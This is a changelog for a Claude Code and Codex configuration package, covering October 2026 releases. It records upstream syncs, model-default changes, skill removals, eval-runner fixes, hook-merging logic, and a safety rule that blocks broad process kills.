- Env vars tracked (2.1.299): `CLAUDE_CODE_IDLE_COMPACT_MIN_TOKENS`, `CLAUDE_CODE_DISABLE_FILE_MENTIONS`, `CLAUDE_CODE_STRICT_INLINE_SHELL_RM_PROMPT`. None are set.
- Docs: `UserPromptSubmit` hooks run before a skill or custom command expands (`docs/hooks-reference.md`); MCP allow rules and agent `tools:` lists match the whole normalized server name (`docs/settings-reference.md`; cc-settings ships no `mcp__` rules); `claude plugin eval` cases accept `disallowed_tools` (`.claude/AGENTS.md`).

**Deletions / Native-now-redundant:** none.

**Files changed:**
- src/schemas/settings.ts, schemas/
- upstream/claude-code-manifest.json
- docs/settings-reference.md, docs/hooks-reference.md, CLAUDE-FULL.md, .claude/AGENTS.md
- src/setup.ts, package.json, plugin.json, .claude-plugin/plugin.json

## [15.61.0] — 2026-10-13

Setup now offers to remove skills cc-settings stopped shipping that older installs left behind. Full installs delete only files the install sentinel recorded, so a skill installed before the sentinel existed survived every reinstall: `~/.claude/skills/effort`, removed from the repo in April, still loaded and still called `high` the default effort. Setup lists the leftovers, asks once (y/N), and moves accepted directories to `~/.claude/backups/retired-skills-<timestamp>`. Non-interactive runs only warn.

A skill qualifies only when its `SKILL.md` is a byte-exact copy of a version cc-settings shipped, checked against the git blob id of every historical copy of each retired name. A user's own skill that reuses a name such as `docs` or `context`, or a shipped copy the user edited, is never offered. `effort` and `pinchtab` join `TOMBSTONE_SKILLS`; they were the two retired names missing from it.

**Files changed:**
- src/lib/managed-skills.ts, src/setup.ts
- tests/legacy-codex-skills.test.ts, tests/fixtures/retired-skills/effort-SKILL.md
- package.json, plugin.json, .claude-plugin/plugin.json

## [15.60.0] — 2026-10-12

Agents write code comments only when the context helps the next agent that reads the code. The AGENTS.md "TODO Comments Are Instructions" guardrail becomes "Comments": no comment by default, one only for an invariant, a non-obvious why, an outside fact, or a warning against a safe-looking edit, and never one that restates the code, narrates the change, addresses the reviewer, or echoes types in JSDoc. `deslopper` auto-removes comments that fail the rule in any language, keeps directives, license headers, and `TODO`/`SHORTCUT:` markers, and lists borderline comments as recommendations.

To fit the 16 KB AGENTS.md budget, the Code Review Rules P1 list now points at the Performance, Accessibility, and React standards instead of restating them, and External Libraries points at the Laziness Ladder. External reviewers that read AGENTS.md (Codex, Copilot) see the same checks in one bullet.

**Files changed:**
- AGENTS.md, agents/deslopper.md, skills/audit/SKILL.md
- package.json, plugin.json, .claude-plugin/plugin.json, src/setup.ts

## [15.59.0] — 2026-10-12

The default session model is Claude Opus 5.5 (`claude-opus-5-5`); the advisor stays on Claude Fable 5.1 (`claude-fable-5-1`), the latest Fable. Fable was the session default since v15.4.0, which spent the weekly pool at about 2x the Opus rate on every turn. Opus 5.5 runs the session at 40% of Fable's per-token price and keeps Fable in the loop where it pays: the advisor reviews the full transcript at decision points, and `/model fable` or a scoped `model: "fable"` subagent remains the step-up for a stuck slice.

Installs that never changed `model` move to Opus 5.5 on the next `setup.sh` through the three-way merge; a user-set model is kept. `advisorModel` keeps the full ID instead of the `fable` alias because the alias resolves to Fable 5 on gateway sessions, which an Opus session pairs with but a Fable 5.1 session silently drops.

**Files changed:**
- config/10-core.json
- docs/agent-models.md, docs/settings-reference.md, CLAUDE-FULL.md
- package.json, plugin.json, .claude-plugin/plugin.json, src/setup.ts

## [15.58.1] — 2026-10-12

`setup.sh --uninstall --dry-run` and `--rollback --dry-run` no longer run for real. Both flags dispatched before the dry-run check, so the "preview" uninstalled or restored for real. The installer now refuses either combination with an error and exits without touching disk.

**Files changed:**
- src/setup.ts, tests/setup-args.test.ts
- package.json, plugin.json, .claude-plugin/plugin.json

## [15.58.0] — 2026-10-12

Sync with Claude Code 2.1.296 and Codex 0.162.1. `bun run tokens` now prices Sonnet 5.5 cache reads at the new rate, so subagent cost is no longer overstated.

**Adopted:**
- Sonnet 5.5 cache reads cost $0.10 per million tokens (2.1.296). `src/lib/token-usage.ts` charged $0.20, which doubled the cache-read cost of every Sonnet 5.5 subagent in the main-vs-subagent split.
- `CLAUDE_CODE_OVERLOADED_RETRY_MAX_DELAY_MS` and `CLAUDE_CODE_WORKFLOW_SUBAGENT_MODEL` (2.1.296) are tracked in the manifest and `docs/settings-reference.md`. Neither is set: workflow agents already run on Sonnet 5.5 through `CLAUDE_CODE_SUBAGENT_MODEL`.
- `autoCompactWindow` agent frontmatter (2.1.296) is documented in `docs/frontmatter-reference.md`. The schema accepts it without type checks until upstream documents its value format.

**Docs only:**
- The default cap on MCP tool descriptions and server instructions is 4,096 characters (2.1.296).
- `claude --debug` logs each hook's command, outcome and duration (2.1.296); `docs/hooks-reference.md` points to it next to `hooks:bench`.

**Deletions / Native-now-redundant:** none. The new `--debug` warning for unrecognized agent frontmatter fields runs only at runtime; the install-time zod check still catches bad values.

Codex 0.162.1 is two bug fixes with nothing to adopt.

**Codex app tracking:** `/cc sync` now covers members who run cc-settings in the Codex desktop app or IDE extension. Those apps publish release notes only on learn.chatgpt.com/docs/changelog, and they read the same `AGENTS.md`, skills, plugins, hooks and `config.toml` as the CLI, so app-only changes could reach Codex users without anyone triaging them. `bun run upstream:scan` now reads that page's RSS feed and reports every entry dated after `appChangelogLastScan` in `upstream/codex-manifest.json` as drift, skipping ChatGPT iOS releases. `bun src/upstream/scan.ts --codex-app-entries` prints those entries verbatim for the sync to triage. A new eval case, `evals/cc-sync-codex-app-changelog`, checks that a sync triages app entries even when neither CLI version moved.

**Files changed:**
- src/lib/token-usage.ts
- docs/settings-reference.md
- docs/frontmatter-reference.md
- docs/hooks-reference.md
- upstream/claude-code-manifest.json
- upstream/codex-manifest.json
- src/setup.ts
- package.json
- plugin.json
- .claude-plugin/plugin.json
- skills/cc/SKILL.md
- src/upstream/scan.ts
- docs/codex.md
- evals/cc-sync-codex-app-changelog/
- CHANGELOG.md

## [15.57.2] — 2026-10-09

The statusline no longer shows a stale "cc vX stale" badge after you install a newer cc-settings mid-session. The badge came from a cache that is only rewritten at SessionStart, so it kept flagging the old version. The statusline now compares the cached version with the installed sentinel and hides the badge once they differ.

**Files changed:**
- src/hooks/statusline.ts
- src/setup.ts, package.json, plugin.json, .claude-plugin/plugin.json

## [15.57.1] — 2026-10-09

`/cc update` accepts a cc-settings checkout cloned over SSH. The origin check compared the remote only against the GitHub HTTPS URL, so a `git@github.com:` or `ssh://git@github.com/` remote was rejected and the update stopped with "no real cc-settings git checkout was found". Both SSH forms now normalize to the HTTPS URL before the comparison; any other host or user is still rejected.

**Files changed:**
- skills/cc/SKILL.md
- tests/plugin-manifest.test.ts
- src/setup.ts, package.json, plugin.json, .claude-plugin/plugin.json

## [15.57.0] — 2026-10-09

Sync with Claude Code 2.1.295 and Codex 0.162.0.

**Adopted:**
- Hook `onFailure: "block"` (Claude Code 2.1.295): `src/schemas/hooks.ts`, `docs/hooks-reference.md`, `config/40-hooks.json`. The Bash safety net now blocks the command when its hook cannot start or times out, instead of letting it through.
- `forceLoginMethod: "gateway"` and `forceLoginGatewayUrl` (2.1.295): `src/schemas/settings.ts`. Settings files that use them parse.
- `CLAUDE_CODE_RETRY_WATCHDOG_MAX_WAIT_MS` (2.1.295): `docs/settings-reference.md`. Caps how long unattended retry mode waits out 429 and 529 errors.
- Claude Haiku 5.5 is the `haiku` alias (2.1.293): `docs/settings-reference.md`, `src/lib/token-usage.ts`, so `bun run tokens` prices Haiku 5.5 turns, including its higher rate above a 100K prompt.

**Docs only:**
- `docs/codex-bridge.md` no longer calls GPT-6 Astra the Codex CLI default; GPT-6.1 Sol is (Codex 0.161.0).
- `subagentStatusLine` payloads carry `agentType` (2.1.293); subagents preload at most 32 skills from `skills:` (2.1.295).

**Files changed:**
- src/schemas/hooks.ts
- src/schemas/settings.ts
- config/40-hooks.json
- src/lib/token-usage.ts
- src/lib/codex-install-state.ts
- tests/token-usage.test.ts
- schemas/settings.schema.json
- docs/hooks-reference.md
- docs/settings-reference.md
- docs/frontmatter-reference.md
- docs/codex-bridge.md
- upstream/claude-code-manifest.json
- upstream/codex-manifest.json

## [15.56.1] — 2026-10-08

`rules/accessibility.md` drops the fluid type rule that asked for `rem + vw` text. Darkroom layouts scale in `vw` to the design frame, so text that grows with browser zoom outgrows its fixed containers and breaks the layout. Type now scales with the layout through the project's type utilities.

## [15.56.0] — 2026-10-08

cc-settings no longer sets `CLAUDE_CODE_EFFORT_LEVEL`. While that variable is set, Claude Code ignores `/effort`, `--effort` and saved per-model levels, so every dev was stuck on `medium` no matter what they chose locally.

**Changed:**
- `config/10-core.json` drops the `CLAUDE_CODE_EFFORT_LEVEL: "medium"` env entry. Each model now starts from Claude Code's own default (`medium` on Opus 5.5 and Sonnet 5.5, `high` on Fable 5.1), and `/effort` choices persist per model.
- Existing installs lose the key on the next setup, `--light` and `--uninstall` included, but only where it still reads `medium`. A value a dev set by hand stays. `stripManagedSettings` now also strips env values the previous install's baseline shipped, so the light and uninstall paths match the full merge's three-way prune.
- The install status check stops expecting the variable.
- `CLAUDE-FULL.md` and `docs/settings-reference.md` describe the unpinned default and warn against exporting the variable.

## [15.55.0] — 2026-10-08

Rules adopt patterns from good-css.com and settle three contradictions.

- Viewport units: `svh` for documents and heroes, `dvh` only for app shells, never `h-screen`/`100vh`. `AGENTS.md`, `rules/style.md`, and `rules/ui-fix.md` agree.
- Reduced motion: `rules/accessibility.md` prescribes the opt-in `no-preference` pattern instead of the global `0.01ms` rule, matching `rules/ui-skills.md`.
- Hover gating: `rules/ui-skills.md` notes that Tailwind v4's `hover:` variant is already gated.
- `rules/style.md`, `rules/accessibility.md`, and `rules/ui-skills.md` add modern CSS bullets: logical properties, `overflow: clip`, intrinsic grids, `@starting-style`, anchor positioning, hit areas, focus rings, fluid type, and press feedback.

## [15.54.0] — 2026-10-07

Twelve skills leave the library: `oracle`, `strategist`, `plan-ceo-review`, `plan-feature`, `adhd`, `project`, `consolidate`, `test`, `tldr`, `lighthouse`, `design-tokens`, and `qa`. The library goes from 38 to 26 skills.

**Why:** a 5-run `eval-ablate` comparison scored vanilla Claude Code level with these skills on every one of their eval cases, so they cost description budget and context without a measured gain.

**Removed:**
- The 12 `skills/<name>/` directories and their 13 `evals/` cases.
- Existing Claude and Codex installs delete the skill directories on the next setup, because all 12 names join `TOMBSTONE_SKILLS`.
- The Claude managed-file manifest moves to v18 and the Codex runtime manifest to v16, so installs made at older versions still validate against the files they own.
- `SKILL_COUNT_BASELINE` drops 38 to 26. `README.md`, `MANUAL.md`, `CLAUDE-FULL.md`, and `docs/skills.md` carry the new count and no longer describe the removed skills.
- Pointers to them in `agents/`, `rules/`, `profiles/`, `docs/`, `skills/audit`, and `skills/harvest` now name a surviving skill or are gone. The `tldr` MCP server and code-map engine are unchanged.
- `oracle` leaves `READ_ONLY_AGENTS` in `src/lib/review-queue.ts`; it was a skill, never an agent.

**Files changed:**
- `skills/`, `evals/`, `src/lib/managed-skills.ts`, `src/lib/claude-managed-file-manifests.ts`, `src/lib/codex-runtime-manifests.ts`, `src/lib/lint-skills.ts`, `src/lib/review-queue.ts`
- `tests/codex-install.test.ts`, `tests/plugin-manifest.test.ts`, `tests/review-queue.test.ts`
- `README.md`, `MANUAL.md`, `CLAUDE-FULL.md`, `docs/`, `agents/`, `rules/`, `profiles/`
- `package.json`, `plugin.json`, `.claude-plugin/plugin.json`, `src/setup.ts`

## [15.53.3] — 2026-10-07

`ship` now finds every required check before it watches a PR, and sessions route PR watching through it instead of writing their own loops.

**Fixed:**
- `skills/ship/SKILL.md` Step 9 reads the base branch's ruleset first. `gh pr checks --required` misses workflows an org ruleset requires, such as `ci-gate`, so earlier watchers waited forever or exited without merging. Required workflows are confirmed by their run on the head commit.
- Step 9 runs one blocking `gh pr checks --watch`, re-runs it once when checks have not registered yet, and counts green only when every required check concluded `success`.
- Land mode merges with `--match-head-commit`, and does not wait on `--auto` in repos that disallow auto-merge.
- `CLAUDE-FULL.md` (Autonomy) routes "merge when green" and "babysit CI" to `ship`, and `skills/fix` points its CI variant at Step 9. A history audit found about 120 hand-written watchers across Claude Code and Codex sessions, costing roughly $110 to $135 in polling turns.

**Files changed:**
- `skills/ship/SKILL.md`
- `skills/fix/SKILL.md`
- `CLAUDE-FULL.md`
- `evals/ship-required-workflow/`
- `package.json`, `plugin.json`, `.claude-plugin/plugin.json`, `src/setup.ts`

## [15.53.2] — 2026-10-07

Sync with Claude Code v2.1.292. Codex stays at v0.160.1.

**Adopted:**
- Agent tool `effort` parameter (2.1.292): `CLAUDE-FULL.md` and `docs/frontmatter-reference.md` say one spawn can run at a different effort without editing the agent file, so a hard slice gets more thinking without raising the default.
- `CLAUDE_CODE_OVERLOADED_RETRY_BASE_DELAY_MS` (2.1.292): tracked in the manifest and documented in `docs/settings-reference.md`; cc-settings does not set it.

**Docs only:**
- `docs/settings-reference.md`: the MCP 2026-07-28 negotiation is the default for local (stdio) servers too.
- `docs/hooks-reference.md`: `<system-reminder>` tags in hook output are escaped before they reach the model.

**Files changed:**
- `CLAUDE-FULL.md`
- `docs/frontmatter-reference.md`
- `docs/settings-reference.md`
- `docs/hooks-reference.md`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `package.json`, `plugin.json`, `.claude-plugin/plugin.json`, `src/setup.ts`

## [15.53.1] — 2026-10-07

The vanilla comparison runner now keeps its results after a run, so a long comparison is not lost when the temp directory is cleaned up. Skills that call helper scripts under `~/.claude/src` now work inside the eval sandbox.

**Fixed:**
- `src/scripts/eval-ablate.ts`: copies the eval results and `report.json` to `~/.claude/tmp/eval-ablate-<timestamp>-<suffix>/` before the temp plugin directory is deleted, and prints that path.
- `src/scripts/eval-ablate.ts`: rejects a repeated `--case` instead of silently keeping only the last one.
- `src/scripts/eval-ablate.ts`: the with-arm SessionStart hook copies `src/` and `node_modules/zod` into the eval home so skills that call `~/.claude/src/scripts` can run.
- `src/scripts/eval-ablate.ts`: labels cases whose skill calls `~/.claude/src` scripts, because the eval sandbox blocks writes to `~/.claude`.

## [15.53.0] — 2026-10-06

The vanilla comparison runner now finishes a full run instead of stopping at a $10 default. On a subscription the cost it reports is the API-equivalent figure, not a bill.

**Changed:**
- `src/scripts/eval-ablate.ts`: no default `--max-cost-usd`. Pass the flag to bound a run. The pre-push gate keeps its $5 ceiling because it runs unattended.

## [15.52.0] — 2026-10-06

The planner agent no longer stops after 25 turns, so a large planning job finishes instead of being cut off. A new runner compares the full cc-settings setup against vanilla Claude Code on the eval cases.

**Changed:**
- `agents/planner.md`: removed `maxTurns: 25`. Effort stays `xhigh`.

**Added:**
- `src/scripts/eval-ablate.ts`: runs the eval cases with skills, agents and the standards loaded against vanilla Claude Code and lists the cases where vanilla scores as well (`--tag`, `--case`, `--runs`, `--max-cost-usd`). Not covered: settings.json hooks and permissions.

**Files changed:**
- `agents/planner.md`, `src/scripts/eval-ablate.ts`, `.claude/AGENTS.md`

## [15.51.0] — 2026-10-06

Synced with Claude Code 2.1.291 and Codex 0.160.1. The new WebSearch refill setting is documented, so a long interactive research session no longer looks capped at 200 searches.

**Adopted:**
- `CLAUDE_CODE_WEB_SEARCH_REFILLS_PER_HOUR` (Claude Code 2.1.290) tracked in the manifest and `docs/settings-reference.md`. Interactive sessions now refill their WebSearch budget at 100 calls per hour instead of stopping at 200. cc-settings does not set it.

**Docs:**
- `docs/hooks-reference.md`: `TeammateIdle` no longer fires from a teammate's own subagents or forks (2.1.290).

**Skipped:** the mods and plugin API additions (`tool.check` `agentId` and `ceiling`, `turn.step` `serverToolUses`, `ThemeKey`/`Color`, `plugin validate` `gatingHooks`) wait until `plugins/types/claude-code.d.ts` is regenerated with `/plugin-types`, which only runs interactively. Also skipped: Managed Agents onboarding, `claude attach`/`logs` by name, Chrome no longer enabled from project settings, `pyright` no longer read-only, the `DISABLE_ATTACHMENTS` and `DISABLE_NONESSENTIAL_TRAFFIC` changes (cc-settings sets neither), and fix-only bullets. Codex 0.160.1 is a Windows remote MCP backport with nothing to adopt. No dedupe.

**Files changed:**
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `docs/settings-reference.md`
- `docs/hooks-reference.md`
- `src/setup.ts`, `package.json`, `plugin.json`, `.claude-plugin/plugin.json`
- `CHANGELOG.md`

## [15.50.0] — 2026-10-06

Four checks from Cursor's [pstack](https://github.com/cursor/plugins/tree/main/pstack) are folded into skills we already ship. The skill count is unchanged. Test reviews now catch tests that would pass even if the code did nothing, perf numbers have to name what limits them, `/poke-holes` proves the one fact a change is safe because of, and `/harvest` turns a repeated correction into a check that fails rather than another prose rule.

**Adopted:**
- `skills/audit/references/test-audit.md`: a quick screen ("would it pass if every import returned `undefined`?"), with T1 extended to weak assertions, T3 to single-constant pins, and T12 to fixture-only assertions. The `tester` agent inherits these through its authoring gate.
- `skills/audit/SKILL.md` perf measurement hygiene: alternating A/B runs, a gap inside the spread counts as no difference, and three questions before reporting a number (what limits it, does it break a physical limit, did the work happen).
- `skills/poke-holes/SKILL.md`: a "Find the one safety fact" step with a 5-level evidence ladder (asserted, cited, walked, ran, reproduced), plus a Safety Fact line in the report.
- `skills/harvest/SKILL.md`: a "Repeated corrections" route that ranks architecture, then types, then a lint whose error names the fix (a stock message does not count), then a test, with prose last. Each check must be shown failing on a real past mistake.

**Skipped:** pstack's mode skill and playbooks, the principle skills, and its review, swarm, and writing skills. They duplicate AGENTS.md guardrails, `/poke-holes`, `/orchestrate`, and the Voice rules. Its model-routing and Grok bot skills are Cursor-specific.

**Files changed:**
- `skills/audit/references/test-audit.md`, `skills/audit/SKILL.md`, `skills/poke-holes/SKILL.md`, `skills/harvest/SKILL.md`
- `evals/harvest-repeated-correction/` (new case, with a fixture repo holding two past corrections and a third offender)
- `CHANGELOG.md`, `package.json`, `plugin.json`, `.claude-plugin/plugin.json`, `src/setup.ts` (version)

## [15.49.0] — 2026-10-05

`security-reviewer` now catches authorization checks that run but do not protect anything. A check with a missing `await`, a boolean result nobody reads, or a check on one id followed by an action on another passed review before, because the check was visibly there.

**Adopted:**
- `agents/security-reviewer.md` auth-bypass checklist gains "Disconnected checks". For TypeScript apps with many authorized call sites it recommends [`gdp-ts`](https://github.com/rauchg/gdp-ts), which makes a sensitive function demand a typed proof about the exact id it acts on. The gdp-ts library and skill stay per project: the skill only applies to codebases that already use it.

**Files changed:**
- `agents/security-reviewer.md`
- `CHANGELOG.md`, `package.json`, `plugin.json`, `.claude-plugin/plugin.json`, `src/setup.ts` (version)

## [15.48.2] — 2026-10-05

The Linear setup docs now cover devs who already connected Linear through the claude.ai web or desktop app. That connector also shows up in Claude Code with a single login, so it brings back workspace switching unless it is disabled there.

**Docs:**
- `docs/settings-reference.md` "Linear: one server per workspace": disable `claude.ai Linear` in `/mcp` (it keeps working in claude.ai chats), change its workspace only from claude.ai, and prefer `/mcp` over `ENABLE_CLAUDEAI_MCP_SERVERS=false`, which hides every connector.

**Files changed:**
- `docs/settings-reference.md`
- `CHANGELOG.md`, `package.json`, `plugin.json`, `.claude-plugin/plugin.json`, `src/setup.ts` (version)

## [15.48.1] — 2026-10-05

`/share-learning` works again. The team-knowledge repo now accepts changes only through a pull request, so the skill's direct write to `main` failed every time with "Changes must be made through a pull request". It now writes the note to a `knowledge/<name>` branch and opens a PR, and the note reaches other agents once that PR merges.

**Fixed:**
- `skills/share-learning/SKILL.md` creates a branch, writes or updates the note on it, opens the PR, and reports the PR URL. It also points at the repo's `lint` check, which enforces the 160-character `summary` limit.
- `docs/knowledge-system.md` and `.claude/AGENTS.md` describe the PR-based write path.

**Files changed:**
- `skills/share-learning/SKILL.md`
- `docs/knowledge-system.md`
- `.claude/AGENTS.md`
- `CHANGELOG.md`, `package.json`, `plugin.json`, `.claude-plugin/plugin.json`, `src/setup.ts` (version)

## [15.48.0] — 2026-10-05

Synced with Claude Code 2.1.289. Codex stays at 0.160.0. Teams behind a gateway that rejects structured outputs now have a documented switch, and the background command time limit is described correctly for interactive sessions.

**Adopted:**
- `CLAUDE_CODE_DISABLE_STRUCTURED_OUTPUTS` (Claude Code 2.1.288) tracked in the manifest and `docs/settings-reference.md`. On Mantle or a gateway that refuses structured outputs, session titles, memory recall and prompt hooks fail without it. cc-settings does not set it.

**Docs:**
- `docs/settings-reference.md`: the background command time limit applies only in unattended sessions (`-p`, Agent SDK, CI, cloud) since 2.1.288. Terminal, desktop app and VS Code sessions have no limit.
- `docs/hooks-reference.md`: `InstructionsLoaded` from a subagent's file access carries `agent_id`, `agent_type` and `effort` (2.1.288).

**Skipped:** mods and plugin API additions (tracked in `docs/plans/mods-migration.md`), LSP `requestTimeout`, the `claude purge` rename, `--max-findings`, per-model `/autocompact`, and fix-only bullets. No dedupe: the new native `rm` and deny-rule fixes overlap `safety-net.ts`, which blocks where they prompt.

**Files changed:**
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `docs/settings-reference.md`
- `docs/hooks-reference.md`
- `src/setup.ts`, `package.json`, `plugin.json`, `.claude-plugin/plugin.json`
- `CHANGELOG.md`

## [15.47.1] — 2026-10-05

Devs in more than one Linear workspace no longer have to reconnect Claude Code every time they switch projects. `docs/settings-reference.md` now documents the team convention: each dev adds one Linear MCP server per workspace, named `linear-<workspace>`, at user scope. Claude Code keys MCP tokens by server name, so a single shared `linear` entry overwrote its login on every workspace switch. cc-settings still ships no Linear server.

**Files changed:** `docs/settings-reference.md`, version sites.

## [15.47.0] — 2026-10-04

The safety net stops an agent from killing your browser while it stops a dev server. Stopping a test server with `lsof -ti :3100 | xargs kill` took down every Chromium window: without `-sTCP:LISTEN`, lsof also lists the browser that has the page open.

**Added:**
- Safety-net rule that blocks kills chosen by search: `pkill`, `killall`, `fuser -k`, `kill -1`, and `kill` fed by `pgrep`, `ps`, `pidof`, or `lsof` without `-sTCP:LISTEN`, in a pipe (`| xargs kill`) or a substitution (`kill $(…)`). It also catches them inside `bash -c`.
- `kill <pid>`, `kill $VAR`, `kill $(cat pidfile)` and `lsof -ti tcp:<port> -sTCP:LISTEN | xargs kill` stay allowed. The block message points to those.
- Known gap: a search and a kill in separate commands (`for p in $(lsof …); do kill $p; done`) is not linked up.

**Files changed:**
- src/hooks/safety-net.ts, tests/safety-net.test.ts
- docs/security-reference.md
- src/setup.ts, package.json, plugin.json, .claude-plugin/plugin.json
- CHANGELOG.md

## [15.46.0] — 2026-10-02

Synced with Claude Code 2.1.287 and Codex 0.160.0. An MCP server that stops connecting after the Claude Code update can now be fixed in cc-settings config without the parser dropping the fix.

**Adopted:**
- `bareElicitationCapability` (Claude Code 2.1.287) in `src/schemas/mcp.ts`. 2.1.287 added URL prompts, such as sign-in, for MCP servers on the 2025-11-25 protocol. A server that no longer connects needs this flag, and the schema now keeps it.
- `CLAUDE_AX_PREPARK_MS` (2.1.287) tracked in the manifest and `docs/settings-reference.md`.

**Docs:**
- `docs/settings-reference.md`: `alwaysLoad: false` now defers every tool of a server, the OTel `user_prompt` event carries `prompt_text` that must be masked like `prompt`, and Opus 4.7+ and Fable default to a 1M window on Bedrock, Vertex, Foundry and the Claude apps gateway.

**Skipped:** Claude Mods (tracked in `docs/plans/mods-migration.md`) and the You should know built-in mod. Codex 0.160.0 touches no surface the installer writes.

**Files changed:**
- src/schemas/mcp.ts, schemas/settings.schema.json, schemas/claude-json.schema.json
- docs/settings-reference.md
- upstream/claude-code-manifest.json
- upstream/codex-manifest.json
- src/setup.ts, package.json, plugin.json, .claude-plugin/plugin.json
- CHANGELOG.md

## [15.45.5] — 2026-10-02

The nightly auto-update finishes its install. On macOS it used to stop partway through every update, and the next `setup.sh` then failed with "Claude managed destination collision".

**Fixed:**
- `registerAutoUpdate` in `src/lib/schedule.ts` writes the plist and skips the `launchctl bootout` and `bootstrap` when setup runs inside the auto-update launchd job (`XPC_SERVICE_NAME` equals the job label). A bootout from inside the job kills the caller and its children, so the install died after copying files and before writing the sentinel. launchd picks up a changed plist at the next login or the next `setup.sh` run from a terminal.
- `restoreAutoUpdateState` skips the same reload inside the job, so recovery from a failed nightly install is not killed either.

**Changed:**
- `docs/troubleshooting.md` names this as the usual cause of the collision error.

## [15.45.4] — 2026-10-02

You can now measure what the hooks cost. `bun run hooks:report` shows how often each hook fires per session, and `bun run hooks:bench` times each synchronous hook on a sample payload without touching your real `~/.claude`. Nothing about how hooks run changes.

**Added:**
- `src/scripts/hook-report.ts` and `src/lib/hook-frequency.ts` count tool calls, prompts, turns and compactions in local transcripts, map them onto the matchers in `config/40-hooks.json`, and list the Stop hook durations Claude Code records. `--bench <file>` multiplies firings by measured latency.
- `src/scripts/hook-bench.ts` replays each synchronous hook under a throwaway `HOME` and reports p50 and p95 per hook and per event.
- Managed-files manifest version 17 and Codex runtime manifest version 15 install the three files. Run from an install, which has no `config/`, both scripts read the hooks in `~/.claude/settings.json`.
- With `--bench`, each tool's calls are priced with that tool's own latency row; a tool with no row is listed as unbenchmarked instead of borrowing another tool's timing.

## [15.45.3] — 2026-10-01

A plugin dropped into `~/.claude/settings.json` now trips the same session-start warning a rogue hook does, and the warning names the entries.

**Fixed:**
- The settings fingerprint covers `enabledPlugins`, `extraKnownMarketplaces` and `pluginConfigs` as well as `hooks`. The session-start warning says which part changed and lists up to ten plugin entries added, removed or changed since the last setup run. A record from before 15.45.3 is checked for hooks only, with a one-line nudge, until setup rewrites it. On a 15.45.3 or later install, a record without the plugin hash is a mismatch.
- The `cc-settings` and `fast-jev-compaction` marketplace entries belong to cc-settings: a setup run replaces a changed repo or `sha` under those names. Marketplaces and plugins you add stay. A setup run, including the unattended nightly auto-update, accepts the plugin keys on disk, whether or not a session has shown the warning.
- The fingerprint does not cover the plugin cache, the plugin store records, or the plugin code itself, which Claude Code fetches from the marketplace's latest commit.
- Setup re-fingerprints after its own `claude plugin install` step, which rewrites the plugin keys.

## [15.45.2] — 2026-10-01

Reinstalling after `CODEX_HOME` moves no longer leaves duplicate cc-settings hooks in `hooks.json`, and setup stops warning about the `[hooks]` table that Codex keeps for its own trust records.

**Fixed:**
- `src/lib/codex-plugin.ts` treats a hook group as cc-settings' own when its runner ends in `darkroom/source/src/scripts/codex-hook.ts`, whatever absolute path comes before it. Groups written under an old home are replaced on install and removed on uninstall.
- The `[hooks]` warning in `config.toml` fires only for hook definitions, not for `[hooks.state]` trust records.
- The "changed since cc-settings read it" error no longer claims a guarantee the check cannot give; the remaining unlocked window is marked as a known shortcut.
- A restore over an unmergeable `hooks.json` has a test showing it throws before any write.

**Changed:**
- The sentinel no longer records `managed_hook_entries_hash`, which nothing read. Existing sentinels that carry it still load, and the next install drops it.
- `docs/codex.md` says hooks.json is rewritten as 2-space JSON and that rollback restores only cc-settings' groups.

## [15.45.1] — 2026-10-01

Setup no longer fails when another tool, such as Programa, already has hooks in `~/.codex/hooks.json`. cc-settings adds its hooks after the existing ones and removes only its own.

**Fixed:**
- `src/lib/codex-plugin.ts` merges the Codex hooks into `$CODEX_HOME/hooks.json` by group instead of owning the whole file. Install, uninstall, rollback and failed-install recovery touch only groups whose handlers run the managed `codex-hook.ts`. A file it cannot merge into (symlink, invalid JSON, unexpected shape, a group mixing cc-settings and other handlers) still stops the install before any write.
- A handler counts as ours only when every command field it has starts with `bun --no-env-file "<managed runner>"`, so wrappers and lookalike paths survive. Light-profile install, uninstall and rollback no longer read `hooks.json`, and rollback checks it before any write. The temp file for a rewrite gets a unique name and is opened with `wx`.
- The sentinel field is now `managed_hook_entries_hash`. A `managed_hooks_hash` from 15.44.0 is ignored, and the first install after the update cleans up that older whole-file copy by group.

## [15.45.0] — 2026-10-01

Claude now asks clarifying questions through the question tool until every decision that changes the work is settled, and a turn can no longer end with the question stuck in prose. Before, progress could freeze on a decision nobody was asked about.

**Changed:**
- `AGENTS.md` "Clarify Before Full Work Mode": any non-trivial solution opens with repeated rounds of up to 4 questions until no fork is left, and a mid-task decision is asked through the tool that turn. The "task size alone is not a reason to ask" line is gone.
- `output-styles/darkroom.md`, `skills/build`, `skills/fix`, `skills/refactor`, `docs/system-overview.md`: say rounds, not one round.
- Managed-file manifest version 16 ships the new hook.

**Added:**
- `src/hooks/ask-gate.ts`, wired as a `Stop` hook: blocks a turn that ends in a prose question with no `AskUserQuestion` call and tells Claude to ask through the tool. Fails open on any error.
- `rules/style.md` "Modern CSS": native `popover`, `:has()`, bounded `@scope`, `text-box: trim-both cap alphabetic`, and `sibling-index()` / `sibling-count()` with a static fallback. From the zeroheight post "New HTML and CSS features you should be using in your design system".

## [15.44.0] — 2026-10-01

Codex now loads the darkroom plugin from the repo's root `plugin.json` and `mcp.json`, the same way it loads any other plugin. Codex ignores hooks in plugins of that format, so `/cc update` now writes the seven Codex hooks to `$CODEX_HOME/hooks.json` as your own hooks. After the update, open `/hooks` in Codex and trust them once more: they run from the new source path under `$CODEX_HOME/darkroom/source`.

**Changed:**
- `plugin.json` and `mcp.json` at the repo root replace `.codex-plugin/plugin.json`. The Claude plugin keeps `.claude-plugin/` and `.mcp.json`; a test keeps both MCP files on the same servers and URLs.
- `src/lib/codex-plugin.ts` generates `$CODEX_HOME/hooks.json` from `hooks/hooks.json` with absolute paths to the managed source. The sentinel records `managed_hooks_hash`, and uninstall, rollback and a failed install remove or restore the file by that hash.
- A full Codex install stops before writing anything when `$CODEX_HOME/hooks.json` exists and is not the one cc-settings wrote. Move those hooks into the `[hooks]` table of `config.toml` or delete the file, then rerun. It also warns when `config.toml` has a `[hooks]` table, because Codex warns about hooks defined in both places.
- `src/scripts/codex-hook.ts` always runs hooks from its own checkout and refuses a `PLUGIN_ROOT` that points anywhere else. It keeps its data in `$CODEX_HOME/plugins/data/darkroom-cc-settings`, the directory the plugin hooks already used for handoffs and logs.
